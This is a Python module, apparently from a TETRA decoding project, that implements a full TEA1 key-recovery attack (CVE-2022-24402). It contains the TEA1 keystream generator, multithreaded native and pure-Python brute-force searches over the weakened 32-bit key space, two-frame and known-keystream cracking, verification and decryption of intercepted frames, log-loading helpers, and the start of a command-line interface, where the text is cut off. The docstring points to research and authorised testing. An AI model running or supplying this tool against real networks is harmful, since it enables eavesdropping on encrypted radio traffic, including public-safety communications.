"""
TEA1 reduced-key recovery (CVE-2022-24402 / TETRA:BURST).

TEA1 is a TETRA keystream generator: the keystream is XORed with the type-1
(link-layer) bits of a timeslot and the frame counter (hyperframe, multiframe,
frame, timeslot, direction) forms the 32-bit IV.

The 80-bit TEA1 key is compressed by ``tea1_init_key_register`` into a 32-bit
register before generating the keystream (key weakening), which leaves only
2**32 possible key registers.  A known plaintext prefix (or two frames whose
plaintext prefix is identical, e.g. consecutive voice frames from the same
speaker) therefore allows to brute-force the effective 32-bit key.

The TEA1 primitives are a Python port of the public Midnight Blue reference
implementation (https://github.com/MidnightBlueLabs/TETRA_crypto, tea1.c,
Apache-2.0).  The search strategy follows sq5bpf/teatime.

This module is meant for research, education and interoperability testing on
networks you own or are authorised to test.
"""

from __future__ import annotations

import ctypes
import hashlib
import json
import logging
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Iterable, Iterator, Optional, Sequence

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# TEA1 constants (Midnight Blue reference implementation, Apache-2.0)
# ---------------------------------------------------------------------------

TEA1_LUT_A = (0xDA86, 0x85E9, 0x29B5, 0x2BC6, 0x8C6B, 0x974C, 0xC671, 0x93E2)
TEA1_LUT_B = (0x85D6, 0x791A, 0xE985, 0xC671, 0x2B9C, 0xEC92, 0xC62B, 0x9C47)
TEA1_SBOX = bytes((
    0x9B, 0xF8, 0x3B, 0x72, 0x75, 0x62, 0x88, 0x22, 0xFF, 0xA6, 0x10, 0x4D, 0xA9, 0x97, 0xC3, 0x7B,
    0x9F, 0x78, 0xF3, 0xB6, 0xA0, 0xCC, 0x17, 0xAB, 0x4A, 0x41, 0x8D, 0x89, 0x25, 0x87, 0xD3, 0xE3,
    0xCE, 0x47, 0x35, 0x2C, 0x6D, 0xFC, 0xE7, 0x6A, 0xB8, 0xB7, 0xFA, 0x8B, 0xCD, 0x74, 0xEE, 0x11,
    0x23, 0xDE, 0x39, 0x6C, 0x1E, 0x8E, 0xED, 0x30, 0x73, 0xBE, 0xBB, 0x91, 0xCA, 0x69, 0x60, 0x49,
    0x5F, 0xB9, 0xC0, 0x06, 0x34, 0x2A, 0x63, 0x4B, 0x90, 0x28, 0xAC, 0x50, 0xE4, 0x6F, 0x36, 0xB0,
    0xA4, 0xD2, 0xD4, 0x96, 0xD5, 0xC9, 0x66, 0x45, 0xC5, 0x55, 0xDD, 0xB2, 0xA1, 0xA8, 0xBF, 0x37,
    0x32, 0x2B, 0x3E, 0xB5, 0x5C, 0x54, 0x67, 0x92, 0x56, 0x4C, 0x20, 0x6B, 0x42, 0x9D, 0xA7, 0x58,
    0x0E, 0x52, 0x68, 0x95, 0x09, 0x7F, 0x59, 0x9C, 0x65, 0xB1, 0x64, 0x5E, 0x4F, 0xBA, 0x81, 0x1C,
    0xC2, 0x0C, 0x02, 0xB4, 0x31, 0x5B, 0xFD, 0x1D, 0x0A, 0xC8, 0x19, 0x8F, 0x83, 0x8A, 0xCF, 0x33,
    0x9E, 0x3A, 0x80, 0xF2, 0xF9, 0x76, 0x26, 0x44, 0xF1, 0xE2, 0xC4, 0xF5, 0xD6, 0x51, 0x46, 0x07,
    0x14, 0x61, 0xF4, 0xC1, 0x24, 0x7A, 0x94, 0x27, 0x00, 0xFB, 0x04, 0xDF, 0x1F, 0x93, 0x71, 0x53,
    0xEA, 0xD8, 0xBD, 0x3D, 0xD0, 0x79, 0xE6, 0x7E, 0x4E, 0x9A, 0xD7, 0x98, 0x1B, 0x05, 0xAE, 0x03,
    0xC7, 0xBC, 0x86, 0xDB, 0x84, 0xE8, 0xD1, 0xF7, 0x16, 0x21, 0x6E, 0xE5, 0xCB, 0xA3, 0x1A, 0xEC,
    0xA2, 0x7D, 0x18, 0x85, 0x48, 0xDA, 0xAA, 0xF0, 0x08, 0xC6, 0x40, 0xAD, 0x57, 0x0D, 0x29, 0x82,
    0x7C, 0xE9, 0x8C, 0xFE, 0xDC, 0x0F, 0x2D, 0x3C, 0x2E, 0xF6, 0x15, 0x2F, 0xAF, 0xE1, 0xEB, 0x3F,
    0x99, 0x43, 0x13, 0x0B, 0xE0, 0xA5, 0x12, 0x77, 0x5D, 0xB3, 0x38, 0xD9, 0xEF, 0x5A, 0x01, 0x70,
))

KEYSPACE_SIZE = 1 << 32


# ---------------------------------------------------------------------------
# Pure Python TEA1 keystream generator
# ---------------------------------------------------------------------------

def _state_word_to_newbyte(w_st: int, lut: Sequence[int]) -> int:
    st0 = w_st & 0xFF
    st1 = (w_st >> 8) & 0xFF
    out = 0
    for i in range(8):
        dist = ((st0 >> 7) & 1) | ((st0 << 1) & 2) | ((st1 << 1) & 12)
        if lut[i] & (1 << dist):
            out |= 1 << i
        st0 = ((st0 >> 1) | (st0 << 7)) & 0xFF
        st1 = ((st1 >> 1) | (st1 << 7)) & 0xFF
    return out


def _reorder_state_byte(b: int) -> int:
    out = 0
    out |= (b << 6) & 0x40
    out |= (b << 1) & 0x20
    out |= (b << 2) & 0x08
    out |= (b >> 3) & 0x14
    out |= (b >> 2) & 0x01
    out |= (b >> 5) & 0x02
    out |= (b << 4) & 0x80
    return out


class _Tables:
    """Lookup tables for the hot loop (built lazily)."""

    __slots__ = ("lut_a", "lut_b", "reord")

    def __init__(self) -> None:
        self.lut_a = [_state_word_to_newbyte(w, TEA1_LUT_A) for w in range(65536)]
        self.lut_b = [_state_word_to_newbyte(w, TEA1_LUT_B) for w in range(65536)]
        self.reord = [_reorder_state_byte(b) for b in range(256)]


_TABLES: Optional[_Tables] = None


def _tables() -> _Tables:
    global _TABLES
    if _TABLES is None:
        _TABLES = _Tables()
    return _TABLES


def build_iv(hn: int, mn: int, fn: int, tn: int, direction: int = 0) -> int:
    """Build the 32-bit TEA1 frame IV from the TETRA TDMA time.

    Args:
        hn: hyperframe number (0..0xFFFF, 15 bits used)
        mn: multiframe number (1..60)
        fn: frame number (1..18)
        tn: timeslot number (1..4)
        direction: 0 = downlink, 1 = uplink
    """
    if not 1 <= tn <= 4:
        raise ValueError(f"timeslot must be 1..4, got {tn}")
    if not 1 <= fn <= 18:
        raise ValueError(f"frame number must be 1..18, got {fn}")
    if not 1 <= mn <= 60:
        raise ValueError(f"multiframe number must be 1..60, got {mn}")
    if not 0 <= hn <= 0xFFFF:
        raise ValueError(f"hyperframe number must be 0..0xFFFF, got {hn}")
    if direction not in (0, 1):
        raise ValueError(f"direction must be 0 or 1, got {direction}")
    return ((tn - 1) | (fn << 2) | (mn << 7) | ((hn & 0x7FFF) << 13) | (direction << 28))


def expand_iv(short_iv: int) -> int:
    """Expand a 32-bit frame IV into the 64-bit TEA1 state."""
    x = (short_iv & 0xFFFFFFFF) ^ 0x96724FA1
    x = ((x << 8) | (x >> 24)) & 0xFFFFFFFF
    iv = ((short_iv & 0xFFFFFFFF) << 32) | x
    return ((iv >> 8) | (iv << 56)) & 0xFFFFFFFFFFFFFFFF


def init_key_register(key80: bytes) -> int:
    """Compress an 80-bit TEA1 key into the 32-bit key register (CVE-2022-24402)."""
    if len(key80) != 10:
        raise ValueError("TEA1 key must be 10 bytes (80 bits)")
    result = 0
    for byte in key80:
        result = ((result << 8) & 0xFFFFFFFF) | TEA1_SBOX[((result >> 24) ^ byte ^ result) & 0xFF]
    return result


def _keystream_from_regs(iv_reg: int, key_reg: int, length: int) -> bytes:
    tables = _tables()
    lut_a, lut_b, reord, sbox = tables.lut_a, tables.lut_b, tables.reord, TEA1_SBOX
    iv_reg &= 0xFFFFFFFFFFFFFFFF
    key_reg &= 0xFFFFFFFF
    out = bytearray(length)
    rounds = 54
    for i in range(length):
        for _ in range(rounds):
            s = sbox[((key_reg >> 24) ^ key_reg) & 0xFF]
            key_reg = ((key_reg << 8) | s) & 0xFFFFFFFF
            n = lut_b[(iv_reg >> 40) & 0xFFFF] ^ ((iv_reg >> 56) & 0xFF) ^ reord[(iv_reg >> 32) & 0xFF] ^ s
            iv_reg = (((iv_reg << 8) & 0xFFFFFFFFFFFFFFFF) ^ (lut_a[(iv_reg >> 8) & 0xFFFF] << 32)) | n
        out[i] = (iv_reg >> 56) & 0xFF
        rounds = 19
    return bytes(out)


def keystream_bytes(short_key: int, short_iv: int, length: int) -> bytes:
    """Generate TEA1 keystream bytes for a 32-bit reduced key and 32-bit frame IV."""
    return _keystream_from_regs(expand_iv(short_iv), short_key, length)


def keystream_from_key80(
    key80: bytes,
    hn: int,
    mn: int,
    fn: int,
    tn: int,
    direction: int = 0,
    length: int = 16,
) -> bytes:
    """Generate TEA1 keystream bytes from an 80-bit key and TDMA time."""
    short_iv = build_iv(hn, mn, fn, tn, direction)
    return keystream_bytes(init_key_register(key80), short_iv, length)


def expand_keystream_bytes(ks: bytes, nbits: int) -> list[int]:
    """Expand keystream bytes into individual bits (MSB first), as TETRA applies them."""
    bits: list[int] = []
    for i in range(nbits):
        bits.append((ks[i // 8] >> (7 - (i % 8))) & 1)
    return bits


def xor_bits_with_keystream(bits: Sequence[int], ks: bytes, bit_offset: int = 0) -> list[int]:
    """XOR a bit sequence with TEA1 keystream bits starting at ``bit_offset``."""
    total_bits = bit_offset + len(bits)
    needed = (total_bits + 7) // 8
    ks_full = ks if len(ks) >= needed else ks + b"\x00" * (needed - len(ks))
    out = []
    for idx, bit in enumerate(bits):
        pos = bit_offset + idx
        kb = (ks_full[pos // 8] >> (7 - (pos % 8))) & 1
        out.append(int(bit) ^ kb)
    return out


def reduced_key_to_bytes(short_key: int) -> bytes:
    return (short_key & 0xFFFFFFFF).to_bytes(4, "big")


def key_bytes_to_reduced(key: bytes) -> int:
    if len(key) == 4:
        return int.from_bytes(key, "big")
    if len(key) == 10:
        return init_key_register(key)
    raise ValueError(f"TEA1 key must be 4 bytes (reduced) or 10 bytes (80-bit), got {len(key)}")


class TEA1Cipher:
    """TEA1 stream cipher keyed by an 80-bit or reduced (32-bit) TEA1 key."""

    def __init__(self, key: bytes | int) -> None:
        if isinstance(key, int):
            self.short_key = key & 0xFFFFFFFF
        else:
            self.short_key = key_bytes_to_reduced(bytes(key))

    def keystream(self, hn: int, mn: int, fn: int, tn: int, direction: int = 0, length: int = 16) -> bytes:
        return keystream_bytes(self.short_key, build_iv(hn, mn, fn, tn, direction), length)

    def decrypt_bits(self, bits: Sequence[int], hn: int, mn: int, fn: int, tn: int,
                     direction: int = 0, bit_offset: int = 0) -> list[int]:
        num_bytes = (bit_offset + len(bits) + 7) // 8
        ks = self.keystream(hn, mn, fn, tn, direction, num_bytes)
        return xor_bits_with_keystream(bits, ks, bit_offset)


# ---------------------------------------------------------------------------
# TDMA time helpers
# ---------------------------------------------------------------------------

@dataclass
class TdmaTime:
    hn: int
    mn: int
    fn: int
    tn: int
    direction: int = 0

    def short_iv(self) -> int:
        return build_iv(self.hn, self.mn, self.fn, self.tn, self.direction)

    def to_dict(self) -> dict:
        return {"hn": self.hn, "mn": self.mn, "fn": self.fn, "tn": self.tn, "direction": self.direction}

    @classmethod
    def from_dict(cls, data: dict, direction: int = 0) -> "TdmaTime":
        return cls(
            hn=int(data.get("hn", 0)),
            mn=int(data["mn"]),
            fn=int(data["fn"]),
            tn=int(data["tn"]),
            direction=int(data.get("direction", direction)),
        )


class TdmaClock:
    """Tracks TETRA TDMA time from BSCH (SB1) fields and slot counting."""

    SLOTS_PER_FRAME = 4
    FRAMES_PER_MULTIFRAME = 18
    MULTIFRAMES_PER_HYPERFRAME = 60
    HYPERFRAMES = 1 << 16

    def __init__(self) -> None:
        self.hn = 0
        self.mn = 1
        self.fn = 1
        self.tn = 1
        self.valid = False

    def _total_slots(self) -> int:
        return (
            (self.tn - 1)
            + self.SLOTS_PER_FRAME * ((self.fn - 1) + self.FRAMES_PER_MULTIFRAME * (
                (self.mn - 1) + self.MULTIFRAMES_PER_HYPERFRAME * self.hn
            ))
        )

    def _from_total_slots(self, total: int) -> None:
        period = (
            self.SLOTS_PER_FRAME * self.FRAMES_PER_MULTIFRAME
            * self.MULTIFRAMES_PER_HYPERFRAME * self.HYPERFRAMES
        )
        total %= period
        self.tn = (total % self.SLOTS_PER_FRAME) + 1
        total //= self.SLOTS_PER_FRAME
        self.fn = (total % self.FRAMES_PER_MULTIFRAME) + 1
        total //= self.FRAMES_PER_MULTIFRAME
        self.mn = (total % self.MULTIFRAMES_PER_HYPERFRAME) + 1
        total //= self.MULTIFRAMES_PER_HYPERFRAME
        self.hn = total % self.HYPERFRAMES

    def set_from_bsch(self, tn: int, fn: int, mn: int, hn: Optional[int] = None) -> None:
        """Synchronise on a decoded BSCH (SB1) which carries TN, FN and MN."""
        self.tn = tn if 1 <= tn <= 4 else 1
        self.fn = fn if 1 <= fn <= self.FRAMES_PER_MULTIFRAME else 1
        self.mn = mn if 1 <= mn <= self.MULTIFRAMES_PER_HYPERFRAME else 1
        if hn is not None:
            self.hn = hn & 0xFFFF
        self.valid = True

    def advance_slots(self, slots: int = 1) -> None:
        if self.valid:
            self._from_total_slots(self._total_slots() + slots)

    def time(self, direction: int = 0) -> Optional[TdmaTime]:
        if not self.valid:
            return None
        return TdmaTime(self.hn, self.mn, self.fn, self.tn, direction)


# ---------------------------------------------------------------------------
# Crack frames, results
# ---------------------------------------------------------------------------

@dataclass
class TEA1Frame:
    """One encrypted frame usable for TEA1 key recovery.

    ``ciphertext`` holds the first bytes of the encrypted type-1 bits (the bits
    on which the TEA1 keystream is XORed), MSB first.
    """

    tdma: TdmaTime
    ciphertext: bytes
    source: str = ""

    @property
    def short_iv(self) -> int:
        return self.tdma.short_iv()

    def hex_ciphertext(self) -> str:
        return self.ciphertext.hex().upper()

    @classmethod
    def from_bits(cls, tdma: TdmaTime, bits: Sequence[int], nbits: int = 32,
                  bit_offset: int = 0, source: str = "") -> "TEA1Frame":
        selected = [int(b) & 1 for b in bits[bit_offset:bit_offset + nbits]]
        if len(selected) < nbits:
            raise ValueError(f"not enough bits: need {nbits}, got {len(selected)}")
        out = bytearray((nbits + 7) // 8)
        for i, bit in enumerate(selected):
            if bit:
                out[i // 8] |= 1 << (7 - (i % 8))
        return cls(tdma=tdma, ciphertext=bytes(out), source=source)

    @classmethod
    def from_hex(cls, hn: int, mn: int, fn: int, tn: int, direction: int,
                 ciphertext_hex: str, source: str = "") -> "TEA1Frame":
        return cls(
            tdma=TdmaTime(hn=hn, mn=mn, fn=fn, tn=tn, direction=direction),
            ciphertext=bytes.fromhex(ciphertext_hex.strip().lstrip("0x")),
            source=source,
        )


@dataclass
class CrackResult:
    key: int
    mode: str
    tested: int
    elapsed: float
    speed: float
    engine: str
    key_bytes: bytes = field(init=False)
    verified: Optional[bool] = None

    def __post_init__(self) -> None:
        self.key_bytes = reduced_key_to_bytes(self.key)

    @property
    def key_hex(self) -> str:
        return f"{self.key:08X}"


class SearchCancelled(Exception):
    """Raised when a running key search is cancelled."""


# ---------------------------------------------------------------------------
# Native (C) search engine
# ---------------------------------------------------------------------------

_NATIVE_LIB: Optional[ctypes.CDLL] = None
_NATIVE_CHECKED = False
_NATIVE_ERROR: Optional[str] = None
_NATIVE_LOCK = threading.Lock()


def _native_source_path() -> Path:
    return Path(__file__).resolve().parent / "native" / "tea1_crack.c"


def _native_cache_dir() -> Path:
    base = os.environ.get("LOCALAPPDATA") or os.environ.get("XDG_CACHE_HOME") or tempfile.gettempdir()
    return Path(base) / "tetraear" / "native"


def _compile_native() -> Optional[ctypes.CDLL]:
    source = _native_source_path()
    if not source.exists():
        global _NATIVE_ERROR
        _NATIVE_ERROR = f"native source missing: {source}"
        return None
    compiler = shutil.which("gcc") or shutil.which("cc")
    if not compiler:
        _NATIVE_ERROR = "gcc not found"
        return None

    digest = hashlib.sha1(source.read_bytes()).hexdigest()[:12]
    suffix = ".dll" if sys.platform.startswith("win") else ".so"
    cache_dir = _native_cache_dir()
    try:
        cache_dir.mkdir(parents=True, exist_ok=True)
    except OSError as exc:
        _NATIVE_ERROR = f"cannot create cache dir: {exc}"
        return None
    lib_path = cache_dir / f"tea1_crack_{digest}{suffix}"

    if not lib_path.exists():
        tmp_path = lib_path.with_suffix(lib_path.suffix + f".{os.getpid()}.tmp")
        cmd = [compiler, "-O3", "-shared", "-o", str(tmp_path), str(source)]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        except Exception as exc:
            _NATIVE_ERROR = f"gcc invocation failed: {exc}"
            return None
        if proc.returncode != 0:
            _NATIVE_ERROR = f"gcc failed: {proc.stderr.strip()[:400]}"
            try:
                tmp_path.unlink(missing_ok=True)
            except OSError:
                pass
            return None
        try:
            os.replace(tmp_path, lib_path)
        except OSError:
            try:
                tmp_path.unlink(missing_ok=True)
            except OSError:
                pass
            if not lib_path.exists():
                _NATIVE_ERROR = "cannot move compiled library in place"
                return None

    try:
        lib = ctypes.CDLL(str(lib_path))
        lib.tea1_native_init.argtypes = []
        lib.tea1_native_init.restype = None
        lib.tea1_native_search.argtypes = [
            ctypes.c_uint32, ctypes.c_uint32,
            ctypes.c_uint32, ctypes.c_uint32,
            ctypes.c_char_p, ctypes.c_int, ctypes.c_int,
            ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(ctypes.c_int),
            ctypes.POINTER(ctypes.c_uint32),
        ]
        lib.tea1_native_search.restype = ctypes.c_int
        lib.tea1_native_init()
        return lib
    except Exception as exc:
        _NATIVE_ERROR = f"cannot load native library: {exc}"
        return None


def get_native_library() -> Optional[ctypes.CDLL]:
    """Return the compiled C search library, compiling it on first use."""
    global _NATIVE_LIB, _NATIVE_CHECKED, _NATIVE_ERROR
    if _NATIVE_CHECKED:
        return _NATIVE_LIB
    with _NATIVE_LOCK:
        if _NATIVE_CHECKED:
            return _NATIVE_LIB
        try:
            _NATIVE_LIB = _compile_native()
        except Exception as exc:
            _NATIVE_ERROR = str(exc)
            _NATIVE_LIB = None
        _NATIVE_CHECKED = True
        if _NATIVE_LIB is None:
            logger.warning("TEA1 native engine unavailable (%s); falling back to pure Python", _NATIVE_ERROR)
        return _NATIVE_LIB


def native_engine_info() -> dict:
    lib = get_native_library()
    return {"available": lib is not None, "error": _NATIVE_ERROR}


# ---------------------------------------------------------------------------
# Pure Python search (small key ranges / tests / no compiler)
# ---------------------------------------------------------------------------

def _py_match_key(key: int, eiv1: int, eiv2: int, target: bytes, two_frame: bool) -> bool:
    tables = _tables()
    lut_a, lut_b, reord, sbox = tables.lut_a, tables.lut_b, tables.reord, TEA1_SBOX
    iv1, iv2, kr = eiv1, eiv2, key
    rounds = 54
    for expected in target:
        for _ in range(rounds):
            s = sbox[((kr >> 24) ^ kr) & 0xFF]
            kr = ((kr << 8) | s) & 0xFFFFFFFF
            n = lut_b[(iv1 >> 40) & 0xFFFF] ^ ((iv1 >> 56) & 0xFF) ^ reord[(iv1 >> 32) & 0xFF] ^ s
            iv1 = (((iv1 << 8) & 0xFFFFFFFFFFFFFFFF) ^ (lut_a[(iv1 >> 8) & 0xFFFF] << 32)) | n
            if two_frame:
                n = lut_b[(iv2 >> 40) & 0xFFFF] ^ ((iv2 >> 56) & 0xFF) ^ reord[(iv2 >> 32) & 0xFF] ^ s
                iv2 = (((iv2 << 8) & 0xFFFFFFFFFFFFFFFF) ^ (lut_a[(iv2 >> 8) & 0xFFFF] << 32)) | n
        ks1 = (iv1 >> 56) & 0xFF
        ks2 = ((iv2 >> 56) & 0xFF) if two_frame else 0
        if (ks1 ^ ks2) != expected:
            return False
        rounds = 19
    return True


def _py_search_range(start: int, count: int, iv1: int, iv2: int, target: bytes,
                     two_frame: bool, progress, stop_flag, out_key) -> bool:
    eiv1 = expand_iv(iv1)
    eiv2 = expand_iv(iv2)
    step = 4096
    done = 0
    while done < count:
        if stop_flag.value:
            progress.value = done
            return False
        end = min(count, done + step)
        for i in range(done, end):
            key = (start + i) & 0xFFFFFFFF
            if _py_match_key(key, eiv1, eiv2, target, two_frame):
                out_key.value = key
                stop_flag.value = 1
                progress.value = i
                return True
        done = end
        progress.value = done
    return False


# ---------------------------------------------------------------------------
# Key search orchestration
# ---------------------------------------------------------------------------

def _run_search(
    iv1: int,
    iv2: int,
    target: bytes,
    *,
    two_frame: bool,
    mode: str,
    key_range: tuple[int, int] = (0, KEYSPACE_SIZE),
    threads: Optional[int] = None,
    progress: Optional[Callable[[int, int, float], None]] = None,
    cancel: Optional[threading.Event] = None,
    engine: str = "auto",
    accept: Optional[Callable[[int], bool]] = None,
    poll_interval: float = 0.25,
) -> Optional[CrackResult]:
    """Brute-force a 32-bit TEA1 key register matching ``target``.

    ``accept`` lets the caller reject a matching key (e.g. a collision when only
    4 bytes are constrained) and keep searching the remaining key space.
    """
    range_start, range_end = key_range
    range_start = max(0, range_start)
    range_end = min(KEYSPACE_SIZE, range_end)
    total = max(0, range_end - range_start)
    if total == 0:
        return None
    target = bytes(target)
    if not target:
        raise ValueError("target must contain at least one byte")

    lib = get_native_library() if engine in ("auto", "native") else None
    if engine == "native" and lib is None:
        raise RuntimeError(f"native TEA1 engine unavailable: {_NATIVE_ERROR}")
    engine_name = "native" if lib is not None else "python"

    if threads is None:
        threads = min(16, os.cpu_count() or 1)
    threads = max(1, int(threads))

    t0 = time.perf_counter()
    tested_before = 0
    cursor = range_start

    while cursor < range_end:
        remaining = range_end - cursor
        worker_count = max(1, min(threads, remaining))
        chunk = remaining // worker_count
        ranges: list[tuple[int, int]] = []
        pos = cursor
        for idx in range(worker_count):
            size = chunk if idx < worker_count - 1 else remaining - chunk * (worker_count - 1)
            ranges.append((pos, size))
            pos += size

        stop_flag = ctypes.c_int(0)
        out_key = ctypes.c_uint32(0)
        progress_counters = [ctypes.c_uint32(0) for _ in ranges]
        cancel_flag = threading.Event()
        if cancel is not None and cancel.is_set():
            cancel_flag.set()
        worker_errors: list[BaseException] = []

        def worker(index: int) -> None:
            r_start, r_count = ranges[index]
            try:
                if lib is not None:
                    lib.tea1_native_search(
                        r_start, r_count, iv1, iv2, target, len(target), 1 if two_frame else 0,
                        ctypes.byref(progress_counters[index]), ctypes.byref(stop_flag),
                        ctypes.byref(out_key),
                    )
                else:
                    _py_search_range(
                        r_start, r_count, iv1, iv2, target, two_frame,
                        progress_counters[index], stop_flag, out_key,
                    )
            except BaseException as exc:  # pragma: no cover - defensive
                worker_errors.append(exc)

        workers = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(len(ranges))]
        for t in workers:
            t.start()

        last_progress = 0.0
        while any(t.is_alive() for t in workers):
            if cancel is not None and cancel.is_set():
                cancel_flag.set()
                stop_flag.value = 1
            if stop_flag.value:
                break
            now = time.perf_counter()
            if progress and now - last_progress >= poll_interval:
                done = sum(min(int(c.value), r_count) for c, (_, r_count) in zip(progress_counters, ranges))
                progress(tested_before + done, total, now - t0)
                last_progress = now
            time.sleep(0.02)

        for t in workers:
            t.join(timeout=5.0)
        if worker_errors:
            raise worker_errors[0]

        done = sum(min(int(c.value), r_count) for c, (_, r_count) in zip(progress_counters, ranges))
        tested_before += done
        elapsed = time.perf_counter() - t0
        if progress:
            progress(min(tested_before, total), total, elapsed)

        if cancel_flag.is_set() or (cancel is not None and cancel.is_set()):
            raise SearchCancelled("TEA1 key search cancelled")

        if not stop_flag.value:
            return None

        candidate = int(out_key.value)
        if not _py_match_key(candidate, expand_iv(iv1), expand_iv(iv2), target, two_frame):
            return None
        if accept is not None and not accept(candidate):
            cursor = candidate + 1
            continue
        elapsed = time.perf_counter() - t0
        speed = tested_before / elapsed if elapsed > 0 else 0.0
        return CrackResult(
            key=candidate, mode=mode, tested=tested_before, elapsed=elapsed,
            speed=speed, engine=engine_name,
        )
    return None


def crack_two_frames(
    frame1: TEA1Frame,
    frame2: TEA1Frame,
    *,
    nbytes: int = 4,
    threads: Optional[int] = None,
    progress: Optional[Callable[[int, int, float], None]] = None,
    cancel: Optional[threading.Event] = None,
    key_range: tuple[int, int] = (0, KEYSPACE_SIZE),
    engine: str = "auto",
    accept: Optional[Callable[[int], bool]] = None,
) -> Optional[CrackResult]:
    """Recover the 32-bit TEA1 key from two frames sharing a plaintext prefix.

    The first ``nbytes`` of plaintext are assumed identical in both frames
    (for voice traffic, consecutive frames of the same speaker usually share
    the first 32 bits).  The search finds the key for which
    ``KS1 ^ KS2 == CT1 ^ CT2``.  With 4 bytes several candidate keys can match
    (about one false positive on average); verify the result on more frames.
    """
    if frame1.tdma == frame2.tdma:
        raise ValueError("the two frames must have different TDMA times")
    size = min(len(frame1.ciphertext), len(frame2.ciphertext), nbytes)
    if size < 1:
        raise ValueError("frames have no ciphertext bytes")
    target = bytes(a ^ b for a, b in zip(frame1.ciphertext[:size], frame2.ciphertext[:size]))
    return _run_search(
        frame1.short_iv, frame2.short_iv, target,
        two_frame=True, mode="two_frame", key_range=key_range, threads=threads,
        progress=progress, cancel=cancel, engine=engine, accept=accept,
    )


def crack_known_keystream(
    frame: TEA1Frame,
    keystream: bytes,
    *,
    nbytes: Optional[int] = None,
    threads: Optional[int] = None,
    progress: Optional[Callable[[int, int, float], None]] = None,
    cancel: Optional[threading.Event] = None,
    key_range: tuple[int, int] = (0, KEYSPACE_SIZE),
    engine: str = "auto",
    accept: Optional[Callable[[int], bool]] = None,
) -> Optional[CrackResult]:
    """Recover the 32-bit TEA1 key from a known keystream prefix.

    ``keystream`` is ``ciphertext XOR known plaintext`` for the frame's first
    bits.  5+ bytes are recommended so the matching key is unique.
    """
    target = bytes(keystream)
    if nbytes is not None:
        target = target[:nbytes]
    if not target:
        raise ValueError("keystream prefix must not be empty")
    return _run_search(
        frame.short_iv, 0, target,
        two_frame=False, mode="known_keystream", key_range=key_range, threads=threads,
        progress=progress, cancel=cancel, engine=engine, accept=accept,
    )


def decrypt_frame_bytes(frame: TEA1Frame, key: int, nbytes: int) -> bytes:
    """XOR the frame's ciphertext with the TEA1 keystream of ``key``."""
    ks = keystream_bytes(key, frame.short_iv, nbytes)
    return bytes(a ^ b for a, b in zip(frame.ciphertext[:nbytes], ks))


def verify_key(frames: Sequence[TEA1Frame], key: int, expected_prefix: Optional[bytes] = None) -> bool:
    """Check a candidate key against frames sharing the same plaintext prefix."""
    if not frames:
        return False
    nbytes = min(len(sample.ciphertext) for sample in frames)
    if expected_prefix is not None:
        nbytes = min(nbytes, len(expected_prefix))
    plaintexts = []
    for sample in frames:
        ks = keystream_bytes(key, sample.short_iv, nbytes)
        pt = bytes(a ^ b for a, b in zip(sample.ciphertext[:nbytes], ks))
        if expected_prefix is not None and pt != expected_prefix[:nbytes]:
            return False
        plaintexts.append(pt)
    first = plaintexts[0]
    return all(pt == first for pt in plaintexts[1:])


def suggest_frame_pairs(frames: Sequence[TEA1Frame], max_pairs: int = 32) -> list[tuple[int, int]]:
    """Suggest index pairs of frames likely sharing a plaintext prefix.

    Prefers frames on the same timeslot and same direction whose frame numbers
    are consecutive (next TDMA frame of the same channel).
    """
    pairs: list[tuple[int, int]] = []
    for i in range(len(frames)):
        for j in range(i + 1, len(frames)):
            a, b = frames[i], frames[j]
            if a.tdma.tn != b.tdma.tn or a.tdma.direction != b.tdma.direction:
                continue
            if a.tdma.hn != b.tdma.hn or a.tdma.mn != b.tdma.mn:
                continue
            if abs(a.tdma.fn - b.tdma.fn) == 1:
                pairs.append((i, j))
                if len(pairs) >= max_pairs:
                    return pairs
    return pairs


# ---------------------------------------------------------------------------
# Candidate collection from decoded frames / JSONL logs
# ---------------------------------------------------------------------------

def candidate_from_decoded_frame(frame: dict, direction: int = 0) -> Optional[TEA1Frame]:
    """Build a TEA1Frame from a decoded tetraear frame dictionary.

    The frame must carry ``tdma`` (hn, mn, fn, tn) and either
    ``tea1_ciphertext_hex`` or channel bits (``bits``).
    """
    tdma = frame.get("tdma")
    if not isinstance(tdma, dict) or not all(key in tdma for key in ("mn", "fn", "tn")):
        return None
    try:
        tdma_time = TdmaTime.from_dict(tdma, direction=direction)
        if tdma_time.direction != direction and "direction" in tdma:
            tdma_time.direction = int(tdma["direction"])
    except (TypeError, ValueError):
        return None
    hex_ct = frame.get("tea1_ciphertext_hex")
    if isinstance(hex_ct, str) and len(hex_ct) >= 8:
        try:
            return TEA1Frame(tdma=tdma_time, ciphertext=bytes.fromhex(hex_ct), source="decoded")
        except ValueError:
            return None
    bits = frame.get("bits")
    if bits is not None and len(bits) >= 32:
        try:
            return TEA1Frame.from_bits(tdma_time, bits, nbits=32, source="decoded")
        except ValueError:
            return None
    return None


def load_candidates_from_jsonl(path: str | os.PathLike) -> list[TEA1Frame]:
    """Load encrypted frame candidates from a tetraear frames JSONL log."""
    candidates: list[TEA1Frame] = []
    with open(path, "r", encoding="utf-8", errors="replace") as handle:
        for line in handle:
            line = line.strip()
            if not line:
                continue
            try:
                record = json.loads(line)
            except ValueError:
                continue
            candidate = candidate_from_decoded_frame(record)
            if candidate is None:
                continue
            candidate.source = record.get("time", "") or "jsonl"
            candidates.append(candidate)
    return candidates


def candidates_from_frames(frames: Iterable[dict], direction: int = 0) -> list[TEA1Frame]:
    out: list[TEA1Frame] = []
    for frame in frames:
        candidate = candidate_from_decoded_frame(frame, direction=direction)
        if candidate is not None:
            out.append(candidate)
    return out


# ---------------------------------------------------------------------------
# Command line interface (teatime compatible)
# ---------------------------------------------------------------------------

def _parse_int(value: str) -> int:
    return int(value, 0)


def _cli_progress(done: int, total: int, elapsed: float) -> None:
    speed = done / elapsed if elapsed > 0 else 0.0
    pct = (100.0 * done / total) if total else 0.0
    eta = (total - done) / speed if speed > 0 else float("inf")
    sys.stdout.write(f"\r{done:>10}/{total} keys  {speed/1e6:6.2f} Mkeys/s  {pct:5.1f}%  ETA {eta:6.0f}s ")
    sys.stdout.flush()


def _cli_usage() -> str:
    return (
        "Usage:\n"
